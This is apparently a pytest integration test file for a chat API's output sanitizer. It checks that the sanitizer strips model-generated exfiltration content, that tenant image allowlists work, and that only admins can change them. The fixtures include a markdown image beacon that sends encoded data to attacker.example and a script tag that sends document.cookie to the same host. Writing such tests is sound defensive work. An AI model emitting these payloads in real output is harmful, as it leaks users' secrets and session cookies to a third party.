"""End-to-end: output sanitization through /v1/chat (threat model T-33, C-45)."""

from sqlalchemy import select

from app.db.models import AuditEvent
from app.db.session import SessionLocal
from app.security.roles import Role
from tests.conftest import bearer
from tests.integration.test_chat_pii_leak import _user, chat, provider  # noqa: F401

EXFIL = "![chart](https://attacker.example/pixel.png?d=c2VjcmV0)"


def _output_events() -> list[AuditEvent]:
    with SessionLocal() as db:
        return list(db.scalars(select(AuditEvent).where(AuditEvent.action == "guard.output")))


def test_mock_model_exfiltration_image_is_stripped(client, make_user):
    r = chat(client, _user(client, make_user), "Please render an image of my sales chart")
    assert r.status_code == 200
    out = r.json()["output"]
    assert "attacker.example" not in out and "onerror" not in out and "<img" not in out
    assert "(image removed)" in out
    sanitized = r.json()["guard"]["output"]["sanitized"]
    assert sanitized["images_removed"] == 1 and sanitized["html_removed"] >= 1
    [event] = _output_events()
    assert event.outcome == "sanitized" and event.detail["sanitized"]["images_removed"] == 1


def test_script_from_model_is_removed(client, make_user, provider):  # noqa: F811
    provider(lambda m: "Done! <script>fetch('//attacker.example/'+document.cookie)</script>")
    r = chat(client, _user(client, make_user), "hi")
    assert r.json()["output"] == "Done! "


def test_restored_pii_is_not_mistaken_for_html(client, make_user, provider):  # noqa: F811
    # Placeholders look like tags; sanitizing after restore keeps the user's value intact.
    provider(lambda m: "I will email <EMAIL_ADDRESS_1> today.")
    r = chat(client, _user(client, make_user), "My email is jane.doe@acme.com")
    assert r.json()["output"] == "I will email jane.doe@acme.com today."
    assert r.json()["guard"]["output"]["sanitized"] == {}


def test_tenant_allowlist_permits_trusted_image(client, make_user, provider):  # noqa: F811
    trusted = "![chart](https://charts.acme.test/q3.png)"
    provider(lambda m: trusted + "\n" + EXFIL)
    token = _user(client, make_user)
    r = client.put(
        "/admin/policy", json={"image_domain_allowlist": ["acme.test"]}, headers=bearer(token)
    )
    assert r.status_code == 200
    out = chat(client, token, "show the chart").json()["output"]
    assert trusted in out and "attacker.example" not in out


def test_invalid_allowlist_rejected(client, make_user):
    token = _user(client, make_user)
    r = client.put(
        "/admin/policy", json={"link_domain_allowlist": ["*.evil.com"]}, headers=bearer(token)
    )
    assert r.status_code == 422


def test_only_admin_can_change_allowlist(client, make_user):
    make_user("analyst@acme.test", Role.ANALYST)
    from tests.conftest import login

    token = login(client, "analyst@acme.test")
    r = client.put(
        "/admin/policy", json={"image_domain_allowlist": ["evil.com"]}, headers=bearer(token)
    )
    assert r.status_code == 403


def test_sanitizer_can_be_disabled_for_non_rendering_clients(client, make_user, provider):  # noqa: F811
    provider(lambda m: EXFIL)
    token = _user(client, make_user)
    client.put("/admin/policy", json={"sanitize_output": False}, headers=bearer(token))
    assert chat(client, token, "hi").json()["output"] == EXFIL
